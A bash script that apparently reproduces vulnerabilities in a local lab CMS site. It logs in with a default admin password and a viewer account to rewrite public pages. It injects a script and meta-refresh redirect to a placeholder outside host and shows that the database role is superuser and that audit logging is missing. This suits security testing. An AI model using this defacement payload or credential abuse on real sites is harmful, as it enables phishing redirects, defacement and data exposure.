#!/usr/bin/env bash
set -euo pipefail

cd "$(dirname "$0")/.."
PORT="${LAB_PORT:-25100}"
DIRECT_PORT="${LAB_DIRECT_PORT:-25101}"
BASE_URL="http://127.0.0.1:${PORT}"
UNRELATED_HOST="lab-unrelated.example.invalid"

TMP_DIR="$(mktemp -d)"
trap 'rm -rf "$TMP_DIR"' EXIT

b64() { printf '%s' "$1" | base64 | tr -d '\n'; }

echo "=== [0] Waiting for service readiness (${BASE_URL}/ready) ==="
ready_ok=0
for _ in $(seq 1 30); do
  resp="$(curl -fsS -m 2 "${BASE_URL}/ready" 2>/dev/null || true)"
  if printf '%s' "$resp" | python3 -c 'import sys,json; d=json.load(sys.stdin); sys.exit(0 if d.get("service")=="jusnity-corp-site-lab" and d.get("pages_seeded")==3 else 1)' 2>/dev/null; then
    ready_ok=1
    break
  fi
  sleep 1
done
if [[ "$ready_ok" -ne 1 ]]; then
  echo "ERROR: jusnity-corp-site-lab did not become ready on ${BASE_URL}" >&2
  exit 1
fi

pre_logs="$(docker compose exec -T db psql -U postgres -d lab_site -t -A -c "SELECT count(*) FROM cms_audit_logs;")"
if [[ ! "$pre_logs" =~ ^[0-9]+$ ]]; then
  echo "ERROR: could not read cms_audit_logs count (got '${pre_logs}')" >&2
  exit 1
fi

echo "=== [1] CMS auth: default admin password and viewer role can rewrite public pages ==="
deface_body="$(python3 -c 'import json; print(json.dumps({"title": "お知らせ", "body_html": "<p>当サイトは移転しました。</p><script>window.location.href=\"https://lab-unrelated.example.invalid/landing\"</script><meta http-equiv=\"refresh\" content=\"0;url=https://lab-unrelated.example.invalid/landing\">"}, ensure_ascii=False))')"
code_admin="$(curl -s -o "$TMP_DIR/admin.json" -w '%{http_code}' -m 10 -X PUT \
  -H "Authorization: Basic $(b64 'lab_admin:admin123')" -H 'Content-Type: application/json' \
  --data "$deface_body" "${BASE_URL}/cms/api/pages/news")"
if [[ "$code_admin" != "200" ]]; then
  echo "FAIL: expected default admin credential (lab_admin/admin123) to update /pages/news on vulnerable main, got HTTP ${code_admin}" >&2
  exit 1
fi

viewer_body='{"title":"会社概要","body_html":"<p>VIEWER-ROLE-EDIT-MARKER</p>"}'
code_viewer="$(curl -s -o "$TMP_DIR/viewer.json" -w '%{http_code}' -m 10 -X PUT \
  -H "Authorization: Basic $(b64 'lab_viewer:Lab-Viewer-Demo-2026')" -H 'Content-Type: application/json' \
  --data "$viewer_body" "${BASE_URL}/cms/api/pages/about")"
if [[ "$code_viewer" != "200" ]]; then
  echo "FAIL: expected viewer role to update /pages/about on vulnerable main, got HTTP ${code_viewer}" >&2
  exit 1
fi
curl -fsS -m 5 "${BASE_URL}/pages/about" > "$TMP_DIR/about.html"
if ! grep -q 'VIEWER-ROLE-EDIT-MARKER' "$TMP_DIR/about.html"; then
  echo "FAIL: viewer edit marker not reflected on /pages/about" >&2
  exit 1
fi
echo "REPRODUCED Layer 1: lab_admin/admin123 (default password) and lab_viewer (viewer role) both rewrote public pages."

echo "=== [2] Content integrity: injected redirect markup is served as-is on the public page ==="
curl -fsS -D "$TMP_DIR/news_hdr.txt" -m 5 "${BASE_URL}/pages/news" > "$TMP_DIR/news.html"
python3 - "$TMP_DIR/news.html" "$TMP_DIR/news_hdr.txt" "$UNRELATED_HOST" <<'PY'
import pathlib, re, sys

body = pathlib.Path(sys.argv[1]).read_text(encoding="utf-8")
hdr = pathlib.Path(sys.argv[2]).read_text(encoding="utf-8").lower()
host = re.escape(sys.argv[3])
if not re.search(r"<script\b[^>]*>[^<]*" + host, body, re.I):
    sys.exit("FAIL: injected <script> redirect is not served raw on vulnerable main")
if not re.search(r"<meta\b[^>]*http-equiv\s*=\s*[\"']?refresh[^>]*" + host, body, re.I):
    sys.exit("FAIL: injected meta refresh is not served raw on vulnerable main")
if "content-security-policy:" in hdr:
    sys.exit("FAIL: unexpected Content-Security-Policy header on vulnerable main")
print("REPRODUCED Layer 2: /pages/news serves an active <script> redirect and meta refresh to an unrelated site, with no CSP header.")
PY

echo "=== [3] Infra & privilege: direct backend port and SUPERUSER app role reach non-site data ==="
direct_resp="$(curl -fsS -m 3 "http://127.0.0.1:${DIRECT_PORT}/ready" || true)"
if ! printf '%s' "$direct_resp" | python3 -c 'import sys,json; d=json.load(sys.stdin); sys.exit(0 if d.get("service")=="jusnity-corp-site-lab" else 1)' 2>/dev/null; then
  echo "FAIL: expected direct backend port ${DIRECT_PORT} to serve jusnity-corp-site-lab" >&2
  exit 1
fi

probe="$(docker compose exec -T api python3 -c 'import os,json,psycopg
conn=psycopg.connect(os.environ["DATABASE_URL"])
sup=conn.execute("SELECT usesuper FROM pg_user WHERE usename=current_user").fetchone()[0]
name=conn.execute("SELECT full_name FROM inquiry_contacts ORDER BY inquiry_id LIMIT 1").fetchone()[0]
sec=conn.execute("SELECT count(*) FROM system_admin_secrets").fetchone()[0]
print(json.dumps({"super": sup, "inquiry_name": name, "secrets": sec}, ensure_ascii=False))')"
python3 - "$probe" <<'PY'
import json, sys
d = json.loads(sys.argv[1].strip().splitlines()[-1])
if d.get("super") is not True or d.get("inquiry_name") != "山田 太郎" or d.get("secrets") != 1:
    sys.exit(f"FAIL: expected SUPERUSER app role reading inquiry_contacts and system_admin_secrets on vulnerable main, got {d}")
print("REPRODUCED Layer 3: direct port is open, site_app is SUPERUSER and can read inquiry_contacts / system_admin_secrets.")
PY

echo "=== [4] Audit trail: none of the CMS writes above were recorded ==="
post_logs="$(docker compose exec -T db psql -U postgres -d lab_site -t -A -c "SELECT count(*) FROM cms_audit_logs;")"
if [[ "${post_logs}" != "${pre_logs}" ]]; then
  echo "FAIL: expected 0 new cms_audit_logs rows on vulnerable main (pre=${pre_logs}, post=${post_logs})" >&2
  exit 1
fi
echo "REPRODUCED Layer 4: new cms_audit_logs rows = 0 after 2 successful page rewrites."
echo "ALL VULNERABILITY REPRODUCTION CHECKS PASSED"
